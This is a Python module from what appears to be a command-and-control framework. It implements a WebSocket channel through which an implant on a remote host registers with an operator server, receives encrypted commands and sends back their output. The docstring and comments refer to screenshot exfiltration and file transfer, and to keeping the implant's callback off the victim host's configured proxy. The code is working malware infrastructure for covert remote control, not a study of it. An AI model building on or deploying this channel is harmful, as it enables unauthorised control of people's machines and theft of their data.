"""WebSocket transport — an alternative to HTTP polling for the command channel.

Selected with `transport.type: websocket` in the config both sides read. HTTP
stays the default; with `type: http` neither side imports this module's optional
dependency.

Two deliberate choices, both of which the earlier draft in this file's previous
life got wrong:

**Synchronous, because the library has a synchronous implementation.**
`websockets.sync` — a thread-per-connection server and a blocking client — so the
implant's beacon loop and the operator console stay synchronous. The alternative,
an asyncio loop on its own thread bridged with
`asyncio.run_coroutine_threadsafe`, would have added a second concurrency model
to a codebase whose whole point is a readable synchronous implant, and would have
made every console command a future to await. The one thing that looks like a
cross-thread send — pushing a command from the console — is not one: each
connection's own thread drains the existing `SessionManager` queue between
`recv()` timeouts. There is no shared-socket write from two threads and no
async/sync boundary to get wrong.

**The dependency floor is 15.0, and `require_websockets()` enforces it.**
`websockets.sync` arrived in 11.0, but the keepalive keywords this module passes
to `connect()` only exist from 15.0: 11-12 reject them outright, 13-14 forward
them through `**kwargs` into `create_connection()`. The resulting TypeError was
reported as "cannot reach the server, retrying", so a resolver honouring a looser
floor produced a transport that never connected to a healthy server. The guard
checks that `connect()` really declares `ping_interval`/`ping_timeout` and raises
a `ConfigError` naming the installed version. `pyproject.toml` declares the same
floor, `tests/test_websocket_transport.py::TestVersionFloor` pins it, and CI's
`websocket-floor` job installs exactly it.

**The WebSocket carries the command channel only.** File transfer (`client
upload` / `client download`, screenshot exfiltration) stays on the HTTP
endpoints, which keep listening on `network.port` in both modes, so the HTTP
listener is an extra port rather than a replacement. Re-implementing chunked
file transfer over frames would fork the protocol for no gain; the handler, its
upload cap and its `.part`-then-rename write path are already tested and stay the
single implementation. The WebSocket consequently listens on its own port
(`transport.ws_port`), because the stdlib HTTP server cannot accept a protocol
upgrade on the same socket.

What is *not* forked is the semantics. Registration, the command queue, the
Fernet envelope and the one-row-per-command activity log are the same code either
way: the server half decrypts with the same `cipher`, registers through the same
`SessionManager.register_client()`, dequeues with the same
`SessionManager.dequeue_command()`, and records output through the same
`SessionManager.record_output()` the HTTP handler calls. Frames are JSON, but the
payloads inside them are the same Fernet tokens — `{"type": "command", "command":
"<fernet>"}` — so the envelope is unchanged and a key mismatch fails the same way.

The wire messages are::

    client -> server  {"type": "register", "client_id": "<fernet>"}
    server -> client  {"type": "registered", "session_id": 3}
    server -> client  {"type": "command", "command": "<fernet>"}
    client -> server  {"type": "output", "output": "<fernet>"}
    client -> server  {"type": "cwd", "cwd": "<fernet>"}

`cwd` exists separately for the same reason `/title` does: a successful `cd`
updates the operator's prompt as well as the log.

Requires the optional extra: `pip install 'c2-tool[websocket]'`. The import is
guarded so an implant that uses HTTP never needs the package.
"""

from __future__ import annotations

import hashlib
import json
import threading
import time
from urllib.parse import urlsplit

from config import ConfigError
from c2.crypto.encryption import create_cipher
from c2.server import console as server_console
from c2.version import version_label

WEBSOCKETS_MISSING = (
    "the websocket transport needs the `websockets` package, which is an optional "
    "extra: pip install 'c2-tool[websocket]'. Either install it or set "
    "transport.type back to \"http\"."
)

# The floor enforced here is a signature check, not a version-string parse: the
# keepalive keywords below are the actual thing this module needs, and a rebuild
# that dropped them should be refused no matter what it calls itself.
WEBSOCKETS_MIN_VERSION = "15.0"

WEBSOCKETS_TOO_OLD = (
    "the websocket transport needs `websockets` >= {minimum}, but {version} is "
    "installed. {reason} Upgrade with: "
    "pip install --upgrade 'websockets>={minimum}'"
)

_OLD_KEEPALIVE = (
    "Versions before {minimum} ship `websockets.sync` yet reject "
    "`ping_interval`/`ping_timeout`, so every connect fails with a TypeError that "
    "this transport reports as an unreachable server."
)
_OLD_NO_SYNC = (
    "`websockets.sync`, the synchronous client this transport is built on, first "
    "appeared in 11.0."
)

try:  # optional extra
    import inspect as _inspect

    import websockets as _websockets

    from websockets.exceptions import ConnectionClosed

    _WEBSOCKETS_VERSION = getattr(_websockets, "__version__", "unknown")

    try:
        from websockets.sync.client import connect as _ws_connect
        from websockets.sync.server import serve as _ws_serve
    except ImportError:
        # Installed, but older than `websockets.sync` (pre-11.0). Reporting this
        # as "package missing" would send the reader to install what is already
        # there, so the state is recorded and the message says "too old".
        _ws_connect = None
        _ws_serve = None
        WEBSOCKETS_AVAILABLE = True
        WEBSOCKETS_VERSION = _WEBSOCKETS_VERSION
        WEBSOCKETS_SUPPORTED = False
        _UNSUPPORTED_REASON = _OLD_NO_SYNC
        _LEGACY_CONNECT_SUPPORTED = False
    else:
        WEBSOCKETS_AVAILABLE = True
        WEBSOCKETS_VERSION = _WEBSOCKETS_VERSION

        # websockets 17 deprecated `connect()` returning a connection instead of a
        # context manager, and offers `legacy=True` to keep the old shape without
        # the warning. Older versions have no such parameter and no warning, so the
        # keyword is passed only when the signature accepts it.
        _connect_params = _inspect.signature(_ws_connect).parameters
        _LEGACY_CONNECT_SUPPORTED = "legacy" in _connect_params
        # 15.0 is the first release whose sync client honours keepalive. 11-12
        # have no such parameters and no `**kwargs` (the TypeError names
        # `connect()`); 13-14 forward them through `**kwargs` into
        # `create_connection()` (the TypeError names that instead). Either way it
        # surfaces at connect time, not at import, which is why it has to be
        # checked here rather than left to the call.
        WEBSOCKETS_SUPPORTED = {"ping_interval", "ping_timeout"} <= set(_connect_params)
        _UNSUPPORTED_REASON = _OLD_KEEPALIVE
except ImportError:  # pragma: no cover - exercised by patching the flag
    _ws_connect = None
    _ws_serve = None
    WEBSOCKETS_AVAILABLE = False
    WEBSOCKETS_VERSION = "not installed"
    WEBSOCKETS_SUPPORTED = False
    _UNSUPPORTED_REASON = ""
    _LEGACY_CONNECT_SUPPORTED = False

    class ConnectionClosed(Exception):
        """Stand-in so the handler's except clauses stay importable."""


# Everything a dropped socket can raise at us. OSError covers a refused
# connection during reconnect; ConnectionClosed covers the peer going away.
CONNECTION_ERRORS = (ConnectionClosed, OSError)

# Close codes in the private-use range, so a refusal in a packet capture is
# distinguishable from a normal shutdown.
CLOSE_BAD_IDENTITY = 4400
CLOSE_BAD_MESSAGE = 4402

# Frames carry one Fernet token of command output, which for the bigger modules
# (a full `client enum all`) can exceed the library's 1 MiB default. 16 MiB is
# well under `server.max_upload_bytes` and keeps a runaway module from eating
# memory on either side.
MAX_FRAME_BYTES = 16 * 1024 * 1024


def require_websockets() -> None:
    """Raise the actionable error when the optional dependency is absent or too old.

    Being too old is the failure this guard exists for. `websockets` 11-14 expose
    `websockets.sync` but reject the keepalive keywords by raising a TypeError
    inside `connect()`, which the client reports as "cannot reach <url>" and
    retries forever — a dependency problem wearing a network symptom. Checking
    the signature here turns that into one message naming the installed version.
    """
    if not WEBSOCKETS_AVAILABLE:
        raise ConfigError(WEBSOCKETS_MISSING)
    if not WEBSOCKETS_SUPPORTED:
        raise ConfigError(
            WEBSOCKETS_TOO_OLD.format(
                minimum=WEBSOCKETS_MIN_VERSION,
                version=WEBSOCKETS_VERSION,
                reason=_UNSUPPORTED_REASON.format(minimum=WEBSOCKETS_MIN_VERSION),
            )
        )


class WebSocketClient:
    """Client half of the WebSocket command channel.

    Synchronous by design: `next_command()` blocks for at most `command_timeout`
    and returns `None` when there is nothing to do, which lets the implant's
    existing `while True` dispatch loop drive this unchanged.
    """

    def __init__(
        self,
        url: str,
        encryption_key: str,
        client_id: str,
        *,
        command_timeout: float = 0.2,
        open_timeout: float = 10.0,
        reconnect_delay: float = 5.0,
        ssl_context=None,
        pinned_fingerprint: str | None = None,
        headers: dict | None = None,
    ):
        require_websockets()
        self.url = url
        self.cipher = create_cipher(encryption_key)
        self.client_id = client_id
        self.command_timeout = command_timeout
        self.open_timeout = open_timeout
        self.reconnect_delay = reconnect_delay
        self.ssl_context = ssl_context
        self.pinned_fingerprint = (
            pinned_fingerprint.replace(":", "").lower() if pinned_fingerprint else None
        )
        self.headers = headers or {}
        self.session_id: int | None = None
        self._conn = None
        self._last_attempt = 0.0
        self._warned_outage = False
        self._lock = threading.Lock()

    # -- connection lifecycle -------------------------------------------------

    def connect(self) -> bool:
        """Open the socket and register. Returns False instead of raising.

        An unreachable server is normal for an implant (it may simply not be up
        yet), so it must be reported, not fatal — but it *is* printed once per
        outage. The helper this replaced retried forever inside a daemon thread
        and swallowed every exception, which turns a misconfigured implant into a
        process that looks alive and does nothing.
        """
        with self._lock:
            if self._conn is not None:
                return True
            self._last_attempt = time.monotonic()
            try:
                self._open()
            except Exception as exc:  # noqa: BLE001 - any failure means "not connected"
                self._report_outage(exc)
                return False
            self._warned_outage = False
            print(
                f"connected to {self.url} over websocket (session {self.session_id}, "
                f"{version_label()})",
                flush=True,
            )
            return True

    def _open(self) -> None:
        kwargs = {
            "additional_headers": self.headers,
            "open_timeout": self.open_timeout,
            # Keepalive is the library's job: the implant may sit inside a long
            # module call and never reach recv() for minutes, and an idle TCP
            # connection through NAT or a load balancer would be dropped.
            "ping_interval": 20,
            "ping_timeout": 20,
            "max_size": MAX_FRAME_BYTES,
        }
        if self.ssl_context is not None:
            kwargs["ssl"] = self.ssl_context
            kwargs["server_hostname"] = urlsplit(self.url).hostname or ""
        else:
            # websockets >= 16 honours ambient proxy settings by default. An
            # implant must not silently route its callback through whatever
            # HTTP_PROXY the victim host happens to have set.
            kwargs["proxy"] = None
        if _LEGACY_CONNECT_SUPPORTED:
            # websockets 17 warns unless `connect()` is used as a context
            # manager. This class owns the connection's lifetime explicitly —
            # it must survive across `next_command()` calls and be closed from
            # `_shutdown_resources()` — so the legacy shape is the honest one.
            kwargs["legacy"] = True

        conn = _ws_connect(self.url, **kwargs)
        try:
            if self.pinned_fingerprint:
                self._check_pin(conn)

            token = self.cipher.encrypt(self.client_id.encode()).decode()
            conn.send(json.dumps({"type": "register", "client_id": token}))
            reply = json.loads(conn.recv(timeout=self.open_timeout))
            if reply.get("type") != "registered":
                raise ConnectionError(f"server refused registration: {reply!r}")
        except Exception:
            try:
                conn.close()
            except Exception:  # noqa: BLE001 - already broken
                pass
            raise
        self.session_id = reply.get("session_id")
        self._conn = conn

    def _check_pin(self, conn) -> None:
        """Compare the peer certificate to the pinned SHA-256.

        mTLS verification happens in the TLS handshake, but on the HTTP path the
        pin is urllib3's `assert_fingerprint`, which does not apply here — so wss
        would silently lose the pin without this check. Same digest format
        `get_cert_fingerprint()` prints, so one value configures both transports.

        A plain `ws://` connection has no peer certificate at all, so a pin can
        never be satisfied: fail closed rather than treat "no certificate" as a
        pass.
        """
        peer = getattr(conn.socket, "getpeercert", None)
        if peer is None:
            raise ConnectionError(
                "a pinned fingerprint is configured but the connection is not TLS "
                "(ws://): use mtls.enabled and a wss:// URL, or clear the pin"
            )
        cert = peer(binary_form=True)
        if not cert:
            raise ConnectionError(
                "a pinned fingerprint is configured but the server presented no certificate"
            )
        digest = hashlib.sha256(cert).hexdigest()
        if digest != self.pinned_fingerprint:
            raise ConnectionError(
                f"server certificate fingerprint {digest} does not match "
                "mtls.pinned_server_fingerprint"
            )

    def _report_outage(self, exc: BaseException) -> None:
        if not self._warned_outage:
            self._warned_outage = True
            print(
                f"cannot reach {self.url} over websocket ({exc.__class__.__name__}: {exc}); "
                f"retrying every {self.reconnect_delay:g}s",
                flush=True,
            )

    def _drop(self, exc: BaseException) -> None:
        """Forget a dead connection so the next call reconnects."""
        with self._lock:
            conn, self._conn = self._conn, None
        if conn is not None:
            try:
                conn.close()
            except Exception:  # noqa: BLE001 - already dead
                pass
        self._report_outage(exc)

    def close(self) -> None:
        with self._lock:
            conn, self._conn = self._conn, None
        if conn is None:
            return
        try:
            conn.close()
        except Exception:  # noqa: BLE001 - closing a dead socket is not an error
            pass

    # -- command channel ------------------------------------------------------

    def next_command(self) -> str | None:
        """Next decrypted command, or None when there is nothing yet.

        Never raises for a network problem: it drops the socket, reports the
        outage once, and lets the beacon loop call back in. A command that
        cannot be decrypted is also dropped rather than retried — the server
        and implant disagree on the key, and looping would just repeat it.
        """
        if self._conn is None:
            if not self._reconnect_due():
                # Not connected and not due to retry yet. Sleeping here keeps
                # the caller's `while True` from spinning at 100% CPU while the
                # server is down; the caller does no pacing of its own once a
                # WebSocket client exists.
                time.sleep(self.command_timeout)
                return None
            if not self.connect():
                return None

        conn = self._conn
        try:
            raw = conn.recv(timeout=self.command_timeout)
        except TimeoutError:
            return None
        except CONNECTION_ERRORS as exc:
            self._drop(exc)
            return None

        try:
            message = json.loads(raw)
        except (TypeError, ValueError):
            return None
        if message.get("type") != "command":
            # The only other frame the server sends is `registered`; ignore
            # anything unknown rather than treating it as a command.
            return None
        try:
            return self.cipher.decrypt(str(message.get("command", "")).encode()).decode()
        except Exception:  # noqa: BLE001 - a bad token is a bad token
            return None

    def _reconnect_due(self) -> bool:
        """Rate-limit reconnects so a down server is retried, not hammered."""
        if time.monotonic() - self._last_attempt < self.reconnect_delay:
            return False
        self._last_attempt = time.monotonic()
        return True

    def post_output(self, message: str, request_type: str = "response") -> bool:
        """Send output back over the socket. False when the socket is gone.

        Takes the same `request_type` the HTTP path passes so the `cd` split
        stays in one place across both transports.
        """
        conn = self._conn
        if conn is None:
            return False
        is_cwd = request_type == "cwd_response"
        kind = "cwd" if is_cwd else "output"
        try:
            token = self.cipher.encrypt(message.encode()).decode()
            conn.send(json.dumps({"type": kind, kind: token}))
            return True
        except CONNECTION_ERRORS as exc:
            self._drop(exc)
            return False


class WebSocketServer:
    """Server half: one thread per implant connection, draining the shared queue.

    `SessionManager` remains the single source of truth for sessions and the
    command queue, so a command queued from the console behaves exactly as it
    does on the HTTP path — including the rule that only the *active* session is
    served.
    """

    def __init__(
        self,
        encryption_key: str,
        session_mgr,
        activity_log=None,
        *,
        path: str = "/ws",
        command_poll_interval: float = 0.2,
        ssl_context=None,
    ):
        require_websockets()
        self.cipher = create_cipher(encryption_key)
        self.session_mgr = session_mgr
        self.activity_log = activity_log
        self.path = path or "/ws"
        self.command_poll_interval = command_poll_interval
        self.ssl_context = ssl_context
        self._server = None
        self._thread: threading.Thread | None = None
        self._lock = threading.Lock()
        self._connections: set = set()
        self._sessions: dict[int, object] = {}

    # -- lifecycle ------------------------------------------------------------

    def start(self, host: str = "", port: int = 8765) -> int:
        """Bind and serve on a background thread. Returns the bound port.

        `host` is passed straight through, so `""` means every interface, the
        same convention as `network.bind_address`.
        """
        kwargs = {"ssl": self.ssl_context} if self.ssl_context is not None else {}
        self._server = _ws_serve(
            self.handle_connection,
            host,
            port,
            process_request=self._check_path,
            max_size=MAX_FRAME_BYTES,
            **kwargs,
        )
        bound_port = self._server.socket.getsockname()[1]
        self._thread = threading.Thread(
            target=self._server.serve_forever, name="c2-websocket", daemon=True
        )
        self._thread.start()
        return bound_port

    def stop(self, timeout: float = 5.0) -> None:
        """Stop accepting, close live connections, join the acceptor thread.

        Live connections are closed explicitly because `Server.shutdown()`
        before websockets 17 only closes the listening socket, which would leave
        handler threads parked in `recv()` and the process unable to exit.
        """
        server, self._server = self._server, None
        if server is None:
            return
        with self._lock:
            connections = list(self._connections)
        for conn in connections:
            try:
                conn.close()
            except Exception:  # noqa: BLE001 - closing a dead socket is not an error
                pass
        server.shutdown()
        if self._thread is not None:
            self._thread.join(timeout=timeout)
            self._thread = None

    def _check_path(self, conn, request):
        """Refuse anything that is not the configured path, as HTTP answers 404."""
        if request.path.split("?", 1)[0] != self.path:
            try:
                return conn.respond(404, "Not Found\n")
            except Exception:  # noqa: BLE001 - library version without respond()
                return None
        return None

    def is_connected(self, session_id: int) -> bool:
        with self._lock:
            return session_id in self._sessions

    # -- per-connection loop --------------------------------------------------

    def handle_connection(self, conn) -> None:
        """Serve one implant until it disconnects.

        The loop is the whole answer to "how does a synchronous console push a
        command to an async stack": it does not push. Between `recv()` timeouts
        this thread pops the shared queue, so the console only ever touches
        `SessionManager` and has no idea which transport the implant uses.
        """
        session_id = self._register(conn)
        if session_id is None:
            return
        try:
            while True:
                raw = self._recv(conn)
                if raw is False:
                    return
                if raw is not None:
                    self._handle_frame(conn, session_id, raw)
                if not self._drain_commands(conn, session_id):
                    return
                # An open socket *is* the beacon. Touching only when a frame
                # arrives would make an idle implant show as "last beacon 600s
                # ago" and invite the operator to prune a live session; a recv
                # timeout above proves the connection is still up.
                self.session_mgr.touch(session_id)
        finally:
            self._unregister(conn, session_id)

    def _recv(self, conn):
        """One frame: the payload, None on timeout, False when the peer is gone."""
        try:
            return conn.recv(timeout=self.command_poll_interval)
        except TimeoutError:
            return None
        except CONNECTION_ERRORS:
            return False

    def _register(self, conn) -> int | None:
        try:
            raw = conn.recv(timeout=30)
        except CONNECTION_ERRORS:
            # Gave up before saying anything. Not an authentication failure, and
            # calling it one sends an operator hunting for a key mismatch.
            return None
        except TimeoutError:
            server_console.say("WebSocket client never sent a registration frame")
            self._reject(conn, CLOSE_BAD_MESSAGE, "registration timed out")
            return None

        try:
            message = json.loads(raw)
            if message.get("type") != "register":
                raise ValueError("expected a register frame")
            client_str = self.cipher.decrypt(str(message.get("client_id", "")).encode()).decode()
        except Exception:  # noqa: BLE001 - bad handshake, close politely
            server_console.say("Failed to decrypt WebSocket client registration")
            self._reject(conn, CLOSE_BAD_IDENTITY, "cannot decrypt client identity")
            return None

        session_id = self.session_mgr.register_client(client_str)
        with self._lock:
            self._connections.add(conn)
            self._sessions[session_id] = conn
        account, hostname = self.session_mgr.get_client_parts(session_id)
        server_console.say(
            f"WebSocket client connected: {account}@{hostname} (session {session_id})"
        )
        if self.activity_log:
            self.activity_log.log_event("ws_connect", f"session_id={session_id}", session_id)
        try:
            conn.send(json.dumps({"type": "registered", "session_id": session_id}))
        except CONNECTION_ERRORS:
            self._unregister(conn, session_id)
            return None
        return session_id

    def _reject(self, conn, code: int, reason: str) -> None:
        try:
            conn.close(code, reason)
        except Exception:  # noqa: BLE001 - peer already gone
            pass
        return None

    def _unregister(self, conn, session_id: int) -> None:
        with self._lock:
            self._connections.discard(conn)
            if self._sessions.get(session_id) is conn:
                del self._sessions[session_id]
        if self.activity_log:
            self.activity_log.log_event("ws_disconnect", f"session_id={session_id}", session_id)

    def _handle_frame(self, conn, session_id: int, raw) -> None:
        try:
            message = json.loads(raw)
        except (TypeError, ValueError):
            return
        kind = message.get("type")
        if kind not in ("output", "cwd"):
            return
        key = "cwd" if kind == "cwd" else "output"
        try:
            text = self.cipher.decrypt(str(message.get(key, "")).encode()).decode()
        except Exception:  # noqa: BLE001 - wrong key or corrupt token
            server_console.say("Failed to decrypt WebSocket response")
            return

        # A frame is proof of life, but the loop's recv timeout already refreshes
        # liveness every command_poll_interval, so nothing extra is needed here.
        server_console.say(text)
        if kind == "cwd":
            # Same two effects as the `/title` POST: move the operator's prompt
            # and give the `cd` its row.
            self.session_mgr.active_cwd = text
        self.session_mgr.record_output(text, session_id)

    def _drain_commands(self, conn, session_id: int) -> bool:
        """Send every queued command for this session. False when the peer died."""
        while session_id == self.session_mgr.active_session_id:
            command = self.session_mgr.dequeue_command(session_id)
            if command is None:
                return True
            # The row is written *before* the frame leaves. On the HTTP path the
            # order is invisible because the implant's result arrives on a new
            # connection a round trip later; here a local implant can answer in
            # microseconds, and a result that beat its row would attach to the
            # previous command. Same rule both ways: one row per command,
            # written before the command can be acted on.
            row_id = (
                self.activity_log.log_command(session_id, command)
                if self.activity_log
                else None
            )
            try:
                token = self.cipher.encrypt(command.encode()).decode()
                conn.send(json.dumps({"type": "command", "command": token}))
            except CONNECTION_ERRORS:
                # Dequeued but never delivered: drop the row and put the command
                # back, rather than lose console input the operator believes was
                # submitted (and leave a row for work never sent).
                if row_id is not None:
                    self.activity_log.delete_command(row_id)
                self.session_mgr.requeue_command(command, session_id)
                return False
            if command.startswith("client kill"):
                account, hostname = self.session_mgr.get_client_parts(session_id)
                # Same call the HTTP path makes: drop the whole record (name,
                # last_seen and queued commands) and re-activate the newest live
                # session, so a WS kill cannot leave a dead id behind.
                self.session_mgr.kill_session(session_id, reason="client kill")
                server_console.say(f"{account}@{hostname} has been killed.")
                return False
        return True
